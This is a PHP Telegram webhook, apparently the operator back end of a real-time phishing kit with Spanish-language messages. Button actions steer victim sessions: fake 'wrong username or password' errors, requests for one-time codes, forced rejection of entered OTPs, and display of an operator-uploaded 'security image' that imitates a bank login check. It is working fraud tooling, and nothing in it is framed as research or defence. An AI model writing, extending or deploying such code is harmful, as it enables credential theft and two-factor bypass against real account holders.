<?php
require_once __DIR__ . '/config.php';

if (TELEGRAM_WEBHOOK_SECRET !== '') {
    $secretHeader = $_SERVER['HTTP_X_TELEGRAM_BOT_API_SECRET_TOKEN'] ?? '';
    if (!hash_equals(TELEGRAM_WEBHOOK_SECRET, $secretHeader)) {
        http_response_code(403);
        echo 'Forbidden';
        exit;
    }
}

$update = json_decode(file_get_contents('php://input') ?: '', true);
if (!is_array($update)) {
    http_response_code(200);
    echo 'OK';
    exit;
}

if (!empty($update['message']['photo'])) {
    $msg = $update['message'];
    $chatId = (string) ($msg['chat']['id'] ?? '');
    if ($chatId !== (string) TELEGRAM_CHAT_ID) {
        http_response_code(200);
        echo 'OK';
        exit;
    }

    $photos = $msg['photo'];
    $best = end($photos);
    $fileId = (string) ($best['file_id'] ?? '');
    $replyMsgId = isset($msg['reply_to_message']['message_id']) ? (int) $msg['reply_to_message']['message_id'] : 0;

    $targetSessionId = null;
    $msgToSync = '';
    $downloaded = false;

    with_sessions_lock(function (array &$sessions) use ($fileId, $replyMsgId, &$targetSessionId, &$msgToSync, &$downloaded) {
        if (empty($sessions) || $fileId === '') return;

        if ($replyMsgId > 0) {
            foreach ($sessions as $sid => $s) {
                if ((int) ($s['telegram_message_id'] ?? 0) === $replyMsgId) {
                    $targetSessionId = $sid;
                    break;
                }
            }
        }
        if ($targetSessionId === null) {
            foreach ($sessions as $sid => $s) {
                if (!empty($s['waiting_custom_image'])) {
                    $targetSessionId = $sid;
                    break;
                }
            }
        }
        if ($targetSessionId === null) {
            $latestTime = -1;
            foreach ($sessions as $sid => $s) {
                $t = (int) ($s['last_seen'] ?? 0);
                if ($t >= $latestTime) {
                    $latestTime = $t;
                    $targetSessionId = $sid;
                }
            }
        }
        if ($targetSessionId === null) return;

        $filename = $targetSessionId . '_' . time() . '.jpg';
        $destPath = CUSTOM_IMG_DIR . '/' . $filename;
        if (!telegram_download_file($fileId, $destPath)) return;
        $downloaded = true;

        $s =& $sessions[$targetSessionId];
        $s['custom_image_file'] = $filename;
        $s['custom_image_seq'] = ((int) ($s['custom_image_seq'] ?? 0)) + 1;
        $s['waiting_custom_image'] = false;
        $s['command'] = 'pedir_imagen';
        $s['status'] = 'security_image';
        $s['error_message'] = '';
        $s['command_seq'] = ((int) ($s['command_seq'] ?? 0)) + 1;
        $s['updated_at'] = date('Y-m-d H:i:s');
        $s['last_extra_line'] = '🖼️ Imagen enviada: usuario habilitado para seleccionar';
        $msgToSync = build_session_telegram_text($s, $s['last_extra_line']);
    });

    if ($targetSessionId !== null && $downloaded && $msgToSync !== '') {
        with_sessions_lock(function (array &$sessions) use ($targetSessionId, $msgToSync) {
            if (isset($sessions[$targetSessionId])) {
                sync_single_session_message($targetSessionId, $sessions[$targetSessionId], $msgToSync);
            }
        });
        telegram_request('sendMessage', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'text' => '✅ Imagen asignada a <code>' . htmlspecialchars($targetSessionId, ENT_QUOTES) . '</code>. Ya puede verla.',
            'parse_mode' => 'HTML',
        ]);
    } else {
        telegram_request('sendMessage', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'text' => '⚠️ No se encontró una sesión activa o falló la descarga de la imagen.',
        ]);
    }

    http_response_code(200);
    echo 'OK';
    exit;
}

if (empty($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cb = $update['callback_query'];
$callbackId = (string) ($cb['id'] ?? '');
$fromId = (string) ($cb['from']['id'] ?? '');
$chatId = (string) ($cb['message']['chat']['id'] ?? '');

if ($chatId !== (string) TELEGRAM_CHAT_ID || ($fromId !== '' && $fromId !== (string) TELEGRAM_CHAT_ID)) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$data = (string) ($cb['data'] ?? '');
$messageId = isset($cb['message']['message_id']) ? (int) $cb['message']['message_id'] : null;

$parts = explode(':', $data, 3);
if (count($parts) !== 3 || $parts[0] !== 'action') {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => '⚠️ Acción no reconocida',
    ]);
    exit;
}

$action = $parts[1];
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[2]);

$actionsMap = [
    'error_login' => [
        'command' => 'error_login',
        'status' => 'user',
        'error' => 'El usuario o la contraseña no son correctos. Inténtalo de nuevo.',
        'toast' => '❌ Error login enviado',
        'label' => '❌ Error login enviado',
        'bump_seq' => true,
    ],
    'pedir_otp' => [
        'command' => 'pedir_otp',
        'status' => 'congrats_identity',
        'error' => '',
        'toast' => '📲 Pedir OTP activado',
        'label' => '📲 Pedir OTP enviado',
        'bump_seq' => true,
    ],
    'error_otp' => [
        'command' => 'error_otp',
        'status' => 'otp_entry',
        'error' => 'El código OTP ingresado no es válido o expiró. Inténtalo de nuevo.',
        'toast' => '⚠️ Error OTP enviado',
        'label' => '⚠️ Error OTP enviado',
        'bump_seq' => true,
    ],
    'pedir_imagen' => [
        'command' => 'waiting_imagen',
        'status' => 'loading_image',
        'error' => '',
        'toast' => 'envia la imagen',
        'label' => '⏳ Esperando que envíes la imagen...',
        'bump_seq' => false,
    ],
];

if (!isset($actionsMap[$action])) {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => '⚠️ Acción inválida',
    ]);
    exit;
}

$cfg = $actionsMap[$action];
$found = false;
$msgToSync = '';

with_sessions_lock(function (array &$sessions) use ($sessionId, $messageId, $action, $cfg, &$found, &$msgToSync) {
    if (!isset($sessions[$sessionId])) {
        return;
    }
    $found = true;
    $s =& $sessions[$sessionId];
    if ($messageId !== null && $messageId > 0 && empty($s['telegram_message_id'])) {
        $s['telegram_message_id'] = $messageId;
    }
    if ($action === 'pedir_imagen') {
        foreach ($sessions as &$other) {
            $other['waiting_custom_image'] = false;
        }
        unset($other);
        $s['waiting_custom_image'] = true;
        $s['custom_image_file'] = '';
    }
    $s['command'] = $cfg['command'];
    $s['status'] = $cfg['status'];
    $s['error_message'] = $cfg['error'];
    if (!empty($cfg['bump_seq'])) {
        $s['command_seq'] = ((int) ($s['command_seq'] ?? 0)) + 1;
    }
    $s['updated_at'] = date('Y-m-d H:i:s');
    $s['last_extra_line'] = '📡 Última acción: <b>' . $cfg['label'] . '</b>';
    $msgToSync = build_session_telegram_text($s, $s['last_extra_line']);
});

if (!$found) {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => '❌ Sesión no encontrada',
        'show_alert' => true,
    ]);
    exit;
}

with_sessions_lock(function (array &$sessions) use ($sessionId, $msgToSync) {
    if (isset($sessions[$sessionId])) {
        sync_single_session_message($sessionId, $sessions[$sessionId], $msgToSync);
    }
});

if ($action === 'pedir_imagen') {
    $sendPayload = [
        'chat_id' => TELEGRAM_CHAT_ID,
        'text' => 'envia la imagen',
    ];
    if ($messageId !== null && $messageId > 0) {
        $sendPayload['reply_to_message_id'] = $messageId;
    }
    telegram_request('sendMessage', $sendPayload);
}

telegram_request('answerCallbackQuery', [
    'callback_query_id' => $callbackId,
    'text' => $cfg['toast'],
]);

echo 'OK';
